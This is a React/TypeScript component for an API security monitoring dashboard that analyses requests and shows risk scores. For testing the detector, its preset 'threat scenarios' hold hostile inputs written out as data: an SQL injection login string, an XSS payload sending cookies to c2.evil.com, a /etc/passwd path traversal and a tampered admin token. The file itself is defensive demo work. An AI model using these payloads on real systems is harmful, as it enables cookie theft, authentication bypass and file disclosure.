import React, { useState } from 'react';
import {
  Globe,
  Shield,
  ShieldAlert,
  ShieldCheck,
  AlertTriangle,
  Lock,
  ArrowRight,
  Code,
  Zap,
  Cpu,
  Activity,
  KeyRound,
  CheckCircle2,
  Ban,
  Radio,
  SlidersHorizontal,
  FileJson
} from 'lucide-react';
import {
  ApiSecurityAnalysisInput,
  ApiSecurityAnalysisResult,
  SecurityEvent
} from '../../types/security';

interface ApiSecurityViewProps {
  onAnalyze: (input: ApiSecurityAnalysisInput) => Promise<ApiSecurityAnalysisResult>;
  onOpenDetails: (event: SecurityEvent) => void;
}

export const ApiSecurityView: React.FC<ApiSecurityViewProps> = ({
  onAnalyze,
  onOpenDetails
}) => {
  const [endpoint, setEndpoint] = useState('/api/v1/users/profile');
  const [method, setMethod] = useState<'GET' | 'POST' | 'PUT' | 'PATCH' | 'DELETE'>('POST');
  const [headersText, setHeadersText] = useState(
    JSON.stringify(
      {
        'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwicm9sZSI6ImFkbWluIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c',
        'Content-Type': 'application/json',
        'Accept': 'application/json'
      },
      null,
      2
    )
  );
  const [parameters, setParameters] = useState(
    JSON.stringify(
      {
        userId: 1042,
        action: 'UPDATE_ROLE',
        isAdmin: true,
        accessLevel: 'SUPERUSER'
      },
      null,
      2
    )
  );
  const [frequency, setFrequency] = useState(4);
  const [sourceIp, setSourceIp] = useState('198.51.100.88');
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const [analysisError, setAnalysisError] = useState('');
  const [result, setResult] = useState<ApiSecurityAnalysisResult | null>(null);

  // One-click API threat scenarios
  const apiPresets = [
    {
      name: 'BOLA / Privilege Escalation',
      tag: 'BOLA / Tamper',
      color: 'border-amber-900/60 text-amber-300 bg-amber-950/30 hover:bg-amber-950/60',
      data: {
        endpoint: '/api/v1/users/admin/grant-role?isAdmin=true',
        method: 'PUT' as const,
        ip: '198.51.100.42',
        freq: 6,
        headers: {
          'Authorization': 'Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMDUifQ.tampered_signature',
          'Content-Type': 'application/json',
          'X-Forwarded-For': '198.51.100.42'
        },
        params: JSON.stringify({ userId: 105, isAdmin: true, role: 'SYSTEM_ADMIN' }, null, 2)
      }
    },
    {
      name: 'SQL Injection in JSON Body',
      tag: 'SQLi',
      color: 'border-rose-900/60 text-rose-300 bg-rose-950/30 hover:bg-rose-950/60',
      data: {
        endpoint: '/api/v1/auth/token',
        method: 'POST' as const,
        ip: '198.51.100.42',
        freq: 5,
        headers: {
          'Content-Type': 'application/json',
          'Accept': 'application/json'
        },
        params: JSON.stringify({ username: "admin' OR '1'='1", password: "' OR 1=1--" }, null, 2)
      }
    },
    {
      name: 'API Cross-Site Scripting (XSS)',
      tag: 'XSS',
      color: 'border-orange-900/60 text-orange-300 bg-orange-950/30 hover:bg-orange-950/60',
      data: {
        endpoint: '/api/v1/webhook/events',
        method: 'POST' as const,
        ip: '203.0.113.45',
        freq: 3,
        headers: {
          'Content-Type': 'application/json',
          'X-API-Key': 'ak_live_sec_prod_99381'
        },
        params: JSON.stringify({ webhookUrl: '<script>document.location="http://c2.evil.com/steal?k="+document.cookie</script>' }, null, 2)
      }
    },
    {
      name: 'API Rate Velocity Spike (65 req/min)',
      tag: 'Rate Limit',
      color: 'border-purple-900/60 text-purple-300 bg-purple-950/30 hover:bg-purple-950/60',
      data: {
        endpoint: '/api/v1/sms/verify-otp',
        method: 'POST' as const,
        ip: '203.0.113.89',
        freq: 65,
        headers: {
          'Content-Type': 'application/json'
        },
        params: JSON.stringify({ phone: '+15550192834', otp: '482910' }, null, 2)
      }
    },
    {
      name: 'Path Traversal via API Param',
      tag: 'Traversal',
      color: 'border-amber-900/60 text-amber-300 bg-amber-950/30 hover:bg-amber-950/60',
      data: {
        endpoint: '/api/v1/files/download?file=../../../../etc/passwd',
        method: 'GET' as const,
        ip: '192.0.2.77',
        freq: 4,
        headers: {
          'Accept': 'application/octet-stream'
        },
        params: 'file=../../../../etc/passwd'
      }
    },
    {
      name: 'Clean Authenticated API Call',
      tag: 'Benign',
      color: 'border-emerald-900/60 text-emerald-300 bg-emerald-950/30 hover:bg-emerald-950/60',
      data: {
        endpoint: '/api/v1/analytics/summary?period=daily',
        method: 'GET' as const,
        ip: '192.168.1.105',
        freq: 3,
        headers: {
          'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyMTIzIiwicm9sZSI6ImFuYWx5c3QifQ.demoValidTokenSignature999',
          'Accept': 'application/json'
        },
        params: 'period=daily'
      }
    }
  ];

  const handleApplyPreset = (preset: typeof apiPresets[0]) => {
    setEndpoint(preset.data.endpoint);
    setMethod(preset.data.method);
    setSourceIp(preset.data.ip);
    setFrequency(preset.data.freq);
    setHeadersText(JSON.stringify(preset.data.headers, null, 2));
    setParameters(preset.data.params);
  };

  const handleAnalyzeSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setIsAnalyzing(true);
    setAnalysisError('');

    try {
      let headers: Record<string, string> = {};
      if (headersText.trim()) {
        try {
          const parsed = JSON.parse(headersText);
          if (typeof parsed !== 'object' || Array.isArray(parsed) || parsed === null) {
            throw new Error('Headers must be a JSON object');
          }
          headers = Object.fromEntries(
            Object.entries(parsed).map(([k, v]) => [k, String(v)])
          );
        } catch {
          throw new Error('Request Headers must be formatted as a valid JSON object, e.g. {"Authorization":"Bearer ..."}');
        }
      }

      const analysisResult = await onAnalyze({
        endpoint: endpoint.trim(),
        method,
        headers,
        parameters: method === 'GET' ? parameters : '',
        body: method !== 'GET' ? parameters : '',
        frequency: Number(frequency),
        sourceIp: sourceIp.trim()
      });

      setResult(analysisResult);
    } catch (err) {
      setAnalysisError(
        err instanceof Error
          ? err.message
          : 'Failed to inspect API request. Ensure SENTRIQ Flask server is operational.'
      );
    } finally {
      setIsAnalyzing(false);
    }
  };

  return (
    <div className="p-6 space-y-6 max-w-7xl mx-auto">
      {/* Header Banner */}
      <div className="flex flex-col md:flex-row md:items-center justify-between gap-4 border-b border-slate-800 pb-4">
        <div>
          <h2 className="text-lg font-bold text-white tracking-tight flex items-center gap-2">
            <Globe className="w-5 h-5 text-cyan-400" />
            API Security Monitoring & Threat Analysis
          </h2>
          <p className="text-xs text-slate-400 font-mono mt-0.5">
            Real-time inspection of RESTful endpoints, HTTP verbs, auth headers, and JSON payloads via the unified SENTRIQ security pipeline
          </p>
        </div>
        <div className="flex items-center gap-3">
          <div className="flex items-center gap-2 text-xs font-mono text-emerald-400 bg-emerald-500/10 border border-emerald-500/20 px-3 py-1.5 rounded-lg">
            <span className="h-2 w-2 rounded-full bg-emerald-400 animate-ping" />
            <span>API IPS ENGINE: ARMED</span>
          </div>
        </div>
      </div>

      {/* Scenario Presets */}
      <div className="bg-slate-900/80 border border-slate-800/90 p-4 rounded-xl space-y-2">
        <div className="text-xs font-semibold text-slate-400 uppercase tracking-wider font-mono flex items-center gap-2">
          <Zap className="w-3.5 h-3.5 text-cyan-400" />
          One-Click API Threat Injection Scenarios:
        </div>
        <div className="grid grid-cols-2 sm:grid-cols-3 lg:grid-cols-6 gap-2">
          {apiPresets.map((p, idx) => (
            <button
              key={idx}
              onClick={() => handleApplyPreset(p)}
              className={`p-2.5 rounded-lg border text-left transition font-mono text-xs flex flex-col justify-between ${p.color}`}
            >
              <span className="text-[10px] text-slate-400 font-semibold">{p.tag}</span>
              <span className="font-bold truncate mt-1">{p.name}</span>
            </button>
          ))}
        </div>
      </div>

      {/* Two-Column Inspection Layout */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        {/* Left: API Request Composer (6 cols) */}
        <div className="lg:col-span-6 bg-slate-900/80 border border-slate-800/90 p-6 rounded-xl space-y-4">
          <div className="flex items-center justify-between border-b border-slate-800 pb-3">
            <h3 className="text-sm font-semibold text-white flex items-center gap-2">
              <SlidersHorizontal className="w-4 h-4 text-cyan-400" />
              API Request Inspector Configuration
            </h3>
            <span className="text-[11px] font-mono text-cyan-400 bg-cyan-950/60 border border-cyan-800/30 px-2 py-0.5 rounded">
              REST / JSON
            </span>
          </div>

          <form onSubmit={handleAnalyzeSubmit} className="space-y-4 text-xs font-mono">
            {analysisError && (
              <div role="alert" className="rounded-lg border border-rose-800 bg-rose-950/40 p-3 text-rose-300">
                {analysisError}
              </div>
            )}

            {/* Method and Endpoint */}
            <div className="grid grid-cols-1 sm:grid-cols-4 gap-3">
              <div className="sm:col-span-1">
                <label className="block text-slate-400 mb-1 font-semibold">HTTP Method</label>
                <select
                  value={method}
                  onChange={(e) => setMethod(e.target.value as any)}
                  className="w-full bg-slate-950 border border-slate-800 rounded-lg p-2.5 text-white font-bold focus:border-cyan-500 outline-none"
                >
                  <option value="GET">GET</option>
                  <option value="POST">POST</option>
                  <option value="PUT">PUT</option>
                  <option value="PATCH">PATCH</option>
                  <option value="DELETE">DELETE</option>
                </select>
              </div>

              <div className="sm:col-span-3">
                <label className="block text-slate-400 mb-1 font-semibold">API Endpoint / Path</label>
                <input
                  type="text"
                  value={endpoint}
                  onChange={(e) => setEndpoint(e.target.value)}
                  required
                  placeholder="/api/v1/users/profile"
                  className="w-full bg-slate-950 border border-slate-800 rounded-lg p-2.5 text-white focus:border-cyan-500 outline-none"
                />
              </div>
            </div>

            {/* Source IP and Velocity */}
            <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
              <div>
                <label className="block text-slate-400 mb-1">Source IP Address</label>
                <input
                  type="text"
                  value={sourceIp}
                  onChange={(e) => setSourceIp(e.target.value)}
                  required
                  placeholder="198.51.100.88"
                  className="w-full bg-slate-950 border border-slate-800 rounded-lg p-2.5 text-white focus:border-cyan-500 outline-none"
                />
              </div>
              <div>
                <label className="block text-slate-400 mb-1">Request Frequency (req/min)</label>
                <input
                  type="number"
                  min={1}
                  max={250}
                  value={frequency}
                  onChange={(e) => setFrequency(Number(e.target.value))}
                  className="w-full bg-slate-950 border border-slate-800 rounded-lg p-2.5 text-white focus:border-cyan-500 outline-none"
                />
              </div>
            </div>

            {/* Request Headers */}
            <div>
              <div className="flex items-center justify-between mb-1">
                <label className="block text-slate-400 font-semibold">
                  Request Headers (JSON format)
                </label>
                <span className="text-[10px] text-slate-500">Authorization / X-API-Key</span>
              </div>
              <textarea
                rows={4}
                value={headersText}
                onChange={(e) => setHeadersText(e.target.value)}
                spellCheck={false}
                placeholder={'{\n  "Authorization": "Bearer ...",\n  "Content-Type": "application/json"\n}'}
                className="w-full bg-slate-950 border border-slate-800 rounded-lg p-2.5 text-cyan-300 focus:border-cyan-500 outline-none font-mono text-[11px]"
              />
              <p className="mt-1 text-[10px] text-slate-500">
                Secrets (Bearer tokens, API keys) are sanitized before persistence and encrypted via AES-256-GCM.
              </p>
            </div>

            {/* JSON / Parameters Body */}
            <div>
              <div className="flex items-center justify-between mb-1">
                <label className="block text-slate-400 font-semibold">
                  JSON Body / Query Parameters
                </label>
                <span className="text-[10px] text-slate-500">Payload Inspection</span>
              </div>
              <textarea
                rows={4}
                value={parameters}
                onChange={(e) => setParameters(e.target.value)}
                spellCheck={false}
                placeholder={'{\n  "id": 105,\n  "role": "admin"\n}'}
                className="w-full bg-slate-950 border border-slate-800 rounded-lg p-2.5 text-white focus:border-cyan-500 outline-none font-mono text-[11px]"
              />
            </div>

            {/* Submit Button */}
            <button
              type="submit"
              disabled={isAnalyzing}
              className="w-full py-3 bg-gradient-to-r from-cyan-600 to-blue-600 hover:from-cyan-500 hover:to-blue-500 font-bold text-white rounded-lg transition-all flex items-center justify-center gap-2 shadow-lg shadow-cyan-950/50 disabled:opacity-50"
            >
              {isAnalyzing ? (
                <>
                  <Activity className="w-4 h-4 animate-spin" />
                  <span>Evaluating Rules, Entropy & ML Anomaly Model...</span>
                </>
              ) : (
                <>
                  <Shield className="w-4 h-4" />
                  <span>Analyze API Request</span>
                </>
              )}
            </button>
          </form>
        </div>

        {/* Right: Security Pipeline Analysis Verdict (6 cols) */}
        <div className="lg:col-span-6 bg-slate-900/80 border border-slate-800/90 p-6 rounded-xl flex flex-col justify-between">
          <div>
            <div className="flex items-center justify-between border-b border-slate-800 pb-3 mb-4">
              <h3 className="text-sm font-semibold text-white flex items-center gap-2">
                <Activity className="w-4 h-4 text-cyan-400" />
                API Security Analysis Verdict
              </h3>
              <span className="text-[11px] font-mono text-slate-500">SENTRIQ 2.0 PIPELINE</span>
            </div>

            {!result ? (
              <div className="p-12 text-center text-slate-500 font-mono text-xs space-y-3">
                <Globe className="w-10 h-10 mx-auto text-slate-600 animate-pulse" />
                <p className="text-slate-400 font-semibold">No API request analyzed yet in this session.</p>
                <p className="text-slate-600">
                  Select a threat scenario preset above or configure an API endpoint and click <strong>Analyze API Request</strong>.
                </p>
                <div className="mt-4 pt-4 border-t border-slate-800/80 text-[11px] text-slate-500 space-y-1 text-left max-w-sm mx-auto">
                  <div className="flex items-center gap-2">
                    <span className="w-1.5 h-1.5 rounded-full bg-cyan-400" />
                    <span>Deterministic Signature Match</span>
                  </div>
                  <div className="flex items-center gap-2">
                    <span className="w-1.5 h-1.5 rounded-full bg-cyan-400" />
                    <span>Behavioral Rate & Entropy Check</span>
                  </div>
                  <div className="flex items-center gap-2">
                    <span className="w-1.5 h-1.5 rounded-full bg-cyan-400" />
                    <span>Isolation Forest AI/ML Model</span>
                  </div>
                  <div className="flex items-center gap-2">
                    <span className="w-1.5 h-1.5 rounded-full bg-cyan-400" />
                    <span>Composite Multi-Factor Risk Score</span>
                  </div>
                </div>
              </div>
            ) : (
              <div className="space-y-4 font-mono text-xs">
                {/* Score & Verdict Banner */}
                <div
                  className={`p-4 rounded-xl border flex items-center justify-between ${
                    result.severity === 'CRITICAL'
                      ? 'bg-rose-950/40 border-rose-800 text-rose-300'
                      : result.severity === 'HIGH'
                      ? 'bg-orange-950/40 border-orange-800 text-orange-300'
                      : result.severity === 'MEDIUM'
                      ? 'bg-amber-950/40 border-amber-800 text-amber-300'
                      : 'bg-emerald-950/40 border-emerald-800 text-emerald-300'
                  }`}
                >
                  <div>
                    <span className="text-[10px] uppercase font-semibold text-slate-400">Risk Score</span>
                    <div className="text-3xl font-extrabold tabular-nums">
                      {result.riskScore} <span className="text-sm font-normal text-slate-400">/ 100</span>
                    </div>
                  </div>
                  <div className="text-center">
                    <span className="text-[10px] uppercase font-semibold text-slate-400">Severity</span>
                    <div className="text-base font-bold">{result.severity}</div>
                  </div>
                  <div className="text-right">
                    <span className="text-[10px] uppercase font-semibold text-slate-400">Action Taken</span>
                    <div className="text-base font-bold underline underline-offset-2">{result.actionTaken}</div>
                  </div>
                </div>

                {/* Endpoint, Method, Auth & IP Status Grid */}
                <div className="grid grid-cols-2 gap-3">
                  <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg">
                    <span className="text-slate-500 text-[10px] block">API ENDPOINT & METHOD</span>
                    <div className="flex items-center gap-1.5 mt-0.5">
                      <span className="px-1.5 py-0.5 rounded bg-cyan-950 text-cyan-400 text-[10px] font-bold border border-cyan-800/40">
                        {result.method}
                      </span>
                      <span className="text-white font-bold truncate text-[11px]">{result.endpoint}</span>
                    </div>
                  </div>

                  <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg">
                    <span className="text-slate-500 text-[10px] block">AUTHENTICATION STATUS</span>
                    <div className="flex items-center gap-1.5 mt-0.5">
                      <KeyRound className="w-3.5 h-3.5 text-cyan-400 shrink-0" />
                      <span className="text-cyan-300 font-semibold truncate text-[11px]">{result.authStatus}</span>
                    </div>
                  </div>

                  <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg">
                    <span className="text-slate-500 text-[10px] block">ATTACK CLASSIFICATION</span>
                    <span className="text-white font-bold block mt-0.5">{result.attackType}</span>
                  </div>

                  <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg">
                    <span className="text-slate-500 text-[10px] block">IP STATUS & QUARANTINE</span>
                    <div className="flex items-center gap-1.5 mt-0.5">
                      {result.ipStatus === 'BLOCKED' || result.ipStatus === 'QUARANTINED' ? (
                        <Ban className="w-3.5 h-3.5 text-rose-400 shrink-0" />
                      ) : (
                        <CheckCircle2 className="w-3.5 h-3.5 text-emerald-400 shrink-0" />
                      )}
                      <span
                        className={`font-bold ${
                          result.ipStatus === 'BLOCKED' || result.ipStatus === 'QUARANTINED'
                            ? 'text-rose-400'
                            : 'text-emerald-400'
                        }`}
                      >
                        {result.ipStatus} ({result.sourceIp})
                      </span>
                    </div>
                  </div>
                </div>

                {/* AI / ML Anomaly Detection Result */}
                <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg space-y-1.5">
                  <div className="flex items-center justify-between">
                    <span className="text-[10px] font-semibold text-cyan-400 flex items-center gap-1.5">
                      <Cpu className="w-3.5 h-3.5 text-cyan-400" />
                      AI / ML ANOMALY DETECTOR ({result.mlAnomaly.detectionMethod || 'Isolation Forest'})
                    </span>
                    <span
                      className={`text-[10px] font-bold px-2 py-0.5 rounded ${
                        result.mlAnomaly.isAnomaly
                          ? 'bg-rose-500/20 text-rose-300 border border-rose-500/30'
                          : 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/30'
                      }`}
                    >
                      {result.mlAnomaly.isAnomaly ? 'ANOMALY DETECTED' : 'NOMINAL PATTERN'}
                    </span>
                  </div>
                  <div className="flex items-center justify-between text-[11px] text-slate-300 pt-1">
                    <span>Isolation Forest Anomaly Score:</span>
                    <span className="font-bold text-white">{result.mlAnomaly.score} / 100</span>
                  </div>
                </div>

                {/* Detection Reason Details */}
                <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg space-y-1">
                  <span className="text-slate-500 text-[10px] block font-semibold">DETECTION EVIDENCE & REASON:</span>
                  <p className="text-slate-300">{result.detectionReason}</p>
                </div>

                {/* Matched Signatures */}
                {result.ruleDetection.length > 0 && (
                  <div className="p-3 bg-slate-950 border border-rose-950/60 rounded-lg space-y-1.5">
                    <span className="text-rose-400 text-[10px] block font-semibold">
                      RULE SIGNATURE MATCHES ({result.ruleDetection.length}):
                    </span>
                    {result.ruleDetection.map((m, idx) => (
                      <div key={idx} className="flex justify-between items-center text-[11px] text-slate-300">
                        <span>{m.label}</span>
                        <span className="text-rose-400 font-bold">+{m.weight} pts</span>
                      </div>
                    ))}
                  </div>
                )}

                {/* Anomaly Flags */}
                {result.anomalyFlags.length > 0 && (
                  <div className="p-3 bg-slate-950 border border-amber-950/60 rounded-lg space-y-1.5">
                    <span className="text-amber-400 text-[10px] block font-semibold">
                      STATISTICAL ANOMALY FLAGS ({result.anomalyFlags.length}):
                    </span>
                    {result.anomalyFlags.map((f, idx) => (
                      <div key={idx} className="text-[11px] text-slate-300">
                        <strong className="text-amber-300">{f.factor}:</strong> {f.detail}
                      </div>
                    ))}
                  </div>
                )}

                {/* Encrypted Forensic Record */}
                <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg space-y-1">
                  <div className="flex items-center justify-between text-slate-400 text-[10px]">
                    <span className="flex items-center gap-1 font-semibold text-cyan-400">
                      <Lock className="w-3 h-3" />
                      ENCRYPTED FORENSIC RECORD (AES-256-GCM)
                    </span>
                    <span>128-bit MAC Tag</span>
                  </div>
                  <div className="text-[10px] font-mono text-cyan-300/80 break-all bg-slate-900/60 p-2 rounded">
                    {result.cipherPreview}
                  </div>
                </div>

                {/* Mitigation Notification */}
                {result.actionTaken === 'BLOCKED' && (
                  <div className="p-3 bg-rose-950/50 border border-rose-700 rounded-lg flex items-center gap-2 text-rose-300 text-[11px]">
                    <ShieldAlert className="w-4 h-4 text-rose-400 shrink-0" />
                    <span>
                      Automated IPS Triggered: Host IP <strong>{result.sourceIp}</strong> has been quarantined in the firewall table.
                    </span>
                  </div>
                )}
              </div>
            )}
          </div>

          {result && result.event && (
            <div className="pt-4 border-t border-slate-800 mt-4 flex justify-end">
              <button
                onClick={() => result.event && onOpenDetails(result.event)}
                className="flex items-center gap-2 px-4 py-2 bg-slate-800 hover:bg-slate-700 text-cyan-300 rounded-lg font-mono text-xs font-semibold transition"
              >
                <span>Inspect Forensic Details & Decrypt</span>
                <ArrowRight className="w-3.5 h-3.5" />
              </button>
            </div>
          )}
        </div>
      </div>
    </div>
  );
};
